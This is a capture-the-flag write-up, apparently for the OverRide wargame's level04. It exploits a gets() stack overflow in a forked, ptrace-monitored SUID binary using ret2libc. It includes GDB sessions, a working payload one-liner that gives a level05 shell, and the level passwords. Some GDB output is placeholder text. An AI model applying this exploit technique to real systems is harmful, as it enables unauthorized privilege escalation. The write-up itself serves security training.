# Project Global instructions
## log with SSH on localhost or IP shown on network (routed to 4242 in QEMU)
```bash
ssh level04@127.0.0.1 -p 42420
```

> Once logged-in, you will have to find a way to read the ".pass" file with the "level0X" user account of the next level (X = number of next level).  
This ".pass" file is located at the home root of each (level00 exclu) user.

***********************************

## LOGIN
Login: level04  
password : kgv3tkEb9h2mLkRsPkXRfc2mHbjMxQzvb2FrgKkf

## Check the home directory and permissions
```bash
level04@OverRide:~$ ls -l
total 8
-rwsr-s---+ 1 level05 users 7797 Sep 10  2016 level04
```

We have an executable file level04 with the SUID bit set, owned by level05.

## Try to run the executable
```bash
level04@OverRide:~$ ./level04
Give me some shellcode, k
test
child is exiting...
```

The program prompts for "shellcode" and then a child process exits. This suggests a fork and some interaction between parent and child.

## Check the file type
```bash
level04@OverRide:~$ file level04 
level04: setuid setgid ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked (uses shared libs), for GNU/Linux 2.6.24, BuildID[sha1]=0x7386c3c1bbd3e4d8fc85f88744379783bf327fd7, not stripped
```

It's a 32-bit ELF executable.

## Decompile the executable with Ghidra or other decompiler
```bash
scp -P 42420 level04@127.0.0.1:level04 .
level04 100% 7797     1.0MB/s   00:00
```

## Key findings from the C code
Refer to level04/source.c for full code:
```bash
// Simplified relevant parts:
int main(void) {
    char s[128]; // Buffer in child process
    pid_t child_pid = fork();

    if (child_pid != 0) { // Parent process
        // Parent waits and uses ptrace to monitor child for execve (syscall 11)
        // If execve is attempted, parent kills child.
        // do {
        //   wait(&stat_loc);
        //   if (WIFEXITED(stat_loc) || WIFSIGNALED(stat_loc)) { /* exit */ }
        //   eax_val = ptrace(PTRACE_PEEKUSER, child_pid, 44, 0); // Read child's EAX
        // } while (eax_val != 11); // Loop if not execve
        // puts("no exec() for you"); kill(child_pid, SIGKILL);
    } else { // Child process
        ptrace(PTRACE_TRACEME, 0, 0, 0); // Allow parent to trace
        puts("Give me some shellcode, k");
        gets(s); // VULNERABILITY: Unsafe gets() into 128-byte buffer 's'
    }
    return 0;
}
```

> The program forks. The parent process traces the child.  
> The child process allows itself to be traced and then uses gets(s) to read input into a 128-byte buffer s. This is a stack-based buffer overflow vulnerability.  
> The parent attempts to prevent the child from using execve directly by monitoring its EAX register for syscall number 11.  

## Exploit Plan: Stack Buffer Overflow in Child + Ret2Libc

> The gets() in the child process is vulnerable.  
> We need to control GDB to follow the child process after the fork().  
> Then, we can perform a standard Ret2Libc attack to call system("/bin/sh"). system() itself uses fork/exec internally, which might bypass the parent's simple execve check on its direct child.  

## 1. Find Addresses for Ret2Libc (within GDB on the target machine)

Set GDB to follow the child process. We can set a breakpoint in main before the fork or in the child's code path.

```bash
level04@OverRide:~$ gdb -q ./level04
Reading symbols from /home/users/level04/level04...(no debugging symbols found)...done.
(gdb) b main
Breakpoint 1, 0x080486cd
(gdb) r
Starting program: /home/users/level04/level04 

Breakpoint 1, 0x080486cd in main ()
(gdb) p system
$1 = {<text variable, no debug info>} 0xf7e6aed0 <system>
(gdb) p exit
$2 = {<text variable, no debug info>} 0xf7e5eb70 <exit>
(gdb) info proc map
# (Output shows mapped memory regions, look for libc, e.g., /lib32/libc-2.15.so)
# Example libc range: 0xf7e2c000 to 0xf7fcc000
process 1841
Mapped address spaces:

        Start Addr   End Addr       Size     Offset objfile
         0x8048000  0x8049000     0x1000        0x0 /home/users/level04/level04
         0x8049000  0x804a000     0x1000        0x0 /home/users/level04/level04
         0x804a000  0x804b000     0x1000     0x1000 /home/users/level04/level04
        0xf7e2b000 0xf7e2c000     0x1000        0x0 
---Type <return> to continue, or q <return> to quit---
        0xf7e2c000 0xf7fcc000   0x1a0000        0x0 /lib32/libc-2.15.so
        0xf7fcc000 0xf7fcd000     0x1000   0x1a0000 /lib32/libc-2.15.so
        0xf7fcd000 0xf7fcf000     0x2000   0x1a0000 /lib32/libc-2.15.so
        0xf7fcf000 0xf7fd0000     0x1000   0x1a2000 /lib32/libc-2.15.so
        0xf7fd0000 0xf7fd4000     0x4000        0x0 
        0xf7fda000 0xf7fdb000     0x1000        0x0 
        0xf7fdb000 0xf7fdc000     0x1000        0x0 [vdso]
        0xf7fdc000 0xf7ffc000    0x20000        0x0 /lib32/ld-2.15.so
        0xf7ffc000 0xf7ffd000     0x1000    0x1f000 /lib32/ld-2.15.so
        0xf7ffd000 0xf7ffe000     0x1000    0x20000 /lib32/ld-2.15.so
        0xfffdd000 0xffffe000    0x21000        0x0 [stack]
(gdb) find 0xf7e2c000, 0xf7fcc000, "/bin/sh" 
0xf7f897ec
1 pattern found.
(gdb) x/s 0xf7f897ec
0xf7f897ec:	 "/bin/sh"
(gdb) q
```

*Addresses:*
- system: 0xf7e6aed0
- exit: 0xf7e5eb70
- "/bin/sh": 0xf7f897ec

## 2. Find the Offset to EIP in the Child Process
```bash
level04@OverRide:~$ gdb -q ./level04
Reading symbols from /home/users/level04/level04...(no debugging symbols found)...done.
(gdb) set follow-fork-mode child
(gdb) r
Starting program: /home/users/level04/level04
[New process 1852] # GDB indicates it's following the child
Give me some shellcode, k # if doesn't display press c for 'continue'
# Paste a long unique pattern (e.g., 200 bytes: Aa0Aa1... generated by pattern_create.rb or online tool)
Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9Ae0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9Ag0Ag1Ag2Ag3Ag4Ag5Ag6Ag7Ag8Ag9Ah0Ah1Ah2Ah3Ah4Ah5Ah6Ah7Ah8Ah9Ai0Ai1Ai2Ai3Ai4Ai5Ai6Ai7Ai8Ai9Aj0Aj1Aj2Aj3Aj4Aj5Aj6Aj7Aj8Aj9

Program received signal SIGSEGV, Segmentation fault.
[Switching to process XXXX]
0xXXXXXXXX in ?? () # EIP will be overwritten by part of the pattern, e.g., 0x6A41366A ('j6Aj')
(gdb) # Use pattern_offset (if available, e.g. with PEDA/GEF) or an online tool 
# with the EIP value (e.g., 0x6A41366A) and the pattern length.
# Assuming the tool gives an offset of 156 for this EIP value.
```

The offset to EIP is found to be 156 bytes.  
This means: s[128] + 24 bytes padding + 4 bytes (saved EBP) = 156 bytes before EIP.

## 3. Craft the Payload

- The payload structure for Ret2Libc system("/bin/sh"):  
JUNK_BYTES (156) + system_addr_little_endian + exit_addr_little_endian + bin_sh_addr_little_endian  

- Python one-liner to generate this (using example addresses):  
"A" * 156 + "\xd0\xae\xe6\xf7" + "\x70\xeb\xe5\xf7" + "\xec\x97\xf8\xf7"  

## Exploit
```bash
level04@OverRide:~$ (python -c 'print "A" * 156 + "\xd0\xae\xe6\xf7" + "\x70\xeb\xe5\xf7" + "\xec\x97\xf8\xf7"'; cat) | ./level04
Give me some shellcode, k
# The payload is sent. The child process overflows.
# EIP is overwritten with system() address.
# Stack is set up for system("/bin/sh").
# system() is called.
whoami
level05
```
We have a shell with level05 privileges.

## Get the flag
```bash
cd ../level05
pwd
/home/users/level05
cat .pass
3v8QLcN5SAhPaZZfEasfmXdwyR59ktDEMAwHF3aN
```

## Access level05
```bash
level04@OverRide:~$ su level05
Password: 3v8QLcN5SAhPaZZfEasfmXdwyR59ktDEMAwHF3aN
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      FILE
No RELRO        No canary found   NX disabled   No PIE          No RPATH   No RUNPATH   /home/users/level05/level05 # checksec for next level's binary
level05@OverRide:~$
```
